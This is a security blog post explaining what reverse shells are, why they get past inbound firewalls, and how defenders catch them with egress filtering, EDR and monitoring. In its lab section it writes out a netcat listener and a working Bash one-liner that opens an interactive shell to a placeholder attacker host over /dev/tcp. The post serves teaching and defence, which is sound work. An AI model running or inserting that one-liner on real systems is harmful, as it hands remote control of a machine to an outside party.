---
author: "Marcin M"
title: "Reverse Shells Explained â€” and How to Detect Them"
date: 2025-03-29T18:29:52Z
lastmod: 2026-12-08T10:00:00+01:00
description: "What a reverse shell is, why it slips past inbound firewalls, how it's used in authorized penetration tests â€” and, most importantly, how blue teams detect and prevent it."
summary: "Understand reverse shells for authorized pentesting and CTFs: why the target connects outbound to defeat inbound firewalls, how to catch a connection with a listener â€” and the defensive controls (egress filtering, EDR, monitoring) that stop them."
aliases: []
draft: false
categories: ["Security", "Pentesting"]
tags: ["reverse shell", "pentest", "blue-team", "networking"]
ShowToc: true
TocOpen: false
searchHidden: false
cover:
  image: "https://marcinmitruk.link/img/Reverse_shell/cover.png"
  alt: "Reverse shells explained and how to detect them"
  relative: false
editPost:
  URL: "https://github.com/Marcin13/posts/blob/master/Reverse_shell.md"
---

A **reverse shell** is one of the most fundamental concepts in offensive security â€” and understanding it is just as important for defenders, because it explains why "we block inbound traffic" is not enough. This post covers what it is, why it works, and how a blue team detects and prevents it.

> **Authorization first.** The techniques here are for **authorized penetration testing, CTFs and lab learning** on systems you own or are explicitly permitted to test. Running a shell on a machine you don't have permission to access is illegal. The point of this article is as much *defensive* as offensive.

## What is a reverse shell?

Normally you connect *to* a server. A reverse shell flips that: the **target connects out to the attacker**, who's waiting with a listener. The attacker then types commands that run on the target.

![Diagram: the compromised target makes an outbound connection through the firewall to the attacker's listener, because firewalls usually permit outbound traffic](https://marcinmitruk.link/img/Reverse_shell/egress.png)

Why go backwards? Because of the firewall. Most networks **block inbound** connections but **allow outbound** ones (so users can browse the web). A reverse shell rides that outbound allowance straight past inbound rules â€” which is exactly the lesson defenders need to internalize.

## How it works (in a lab)

**1. The tester starts a listener** on a machine they control:

```bash
nc -lvnp 4444
```

- `-l` listen, `-v` verbose, `-n` no DNS, `-p 4444` the port.

**2. The target connects back.** A classic Bash one-liner:

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

- `bash -i` â€” an interactive shell.
- `>& /dev/tcp/ATTACKER_IP/4444` â€” redirects its input/output to a TCP socket to the attacker.
- `0>&1` â€” ties stdin to that same socket.

When it connects, the listener shows the inbound call and hands over a prompt running on the target:

```text
connect to [ATTACKER_IP] from (UNKNOWN) [TARGET_IP] 51210
```

That's the whole mechanism. (A raw `nc` shell is unstable; testers usually "upgrade" it to a proper PTY â€” a lab nicety, not the point here.)

> **Note on cloud listeners:** if your listener is on a VPS/AWS/Oracle box, the listening port must be open in the provider's firewall too â€” same two-layer idea as [opening a port on Oracle Cloud](/posts/cant-access-oracle-cloud-always-free-compute-http-port-80/).

## How defenders detect and prevent it

This is the part that matters most. Because the target dials **out**, inbound firewall rules won't save you. Defend the exit and the endpoint:

| Control | Why it stops (or catches) a reverse shell |
| --- | --- |
| **Egress filtering / allow-lists** | Deny outbound by default; only permit known destinations and ports. A shell to a random IP:4444 simply can't leave. |
| **EDR / behavioural detection** | Flags a shell process (`bash`, `sh`, `powershell`) spawning a network socket, or Bash touching **`/dev/tcp`** â€” a huge red flag. |
| **Outbound connection monitoring** | Alert on servers making unexpected outbound connections, odd ports, long-lived sessions, or beaconing patterns. |
| **Least privilege & app allow-listing** | Limits what a compromised process can do and whether it can spawn a shell at all. |
| **Logging (auditd / Sysmon)** | Records process creation and network connections so you can hunt and investigate after the fact. |

The single highest-value takeaway: **monitor and restrict outbound traffic**, not just inbound. Most organisations lock the front door and leave the back door wide open.

## Why this matters for everyone

Reverse shells are the payload behind countless real incidents â€” a malicious attachment, an exploited web app, a poisoned dependency all tend to end in "the box called home." Knowing the mechanism lets you:

- **As a tester:** demonstrate impact in an authorized engagement.
- **As a defender:** write detections, justify egress filtering, and recognise the pattern in logs.

## Summary

- A reverse shell makes the **target connect outbound**, defeating inbound-only firewalls.
- A listener (`nc -lvnp`) plus an outbound connection from the target is the whole idea â€” for **authorized** testing only.
- Defenders win at the **exit and the endpoint**: egress filtering, EDR that spots shells opening sockets and `/dev/tcp`, and outbound-connection monitoring.
- The lesson for everyone: **watch what leaves your network**, not just what tries to enter.
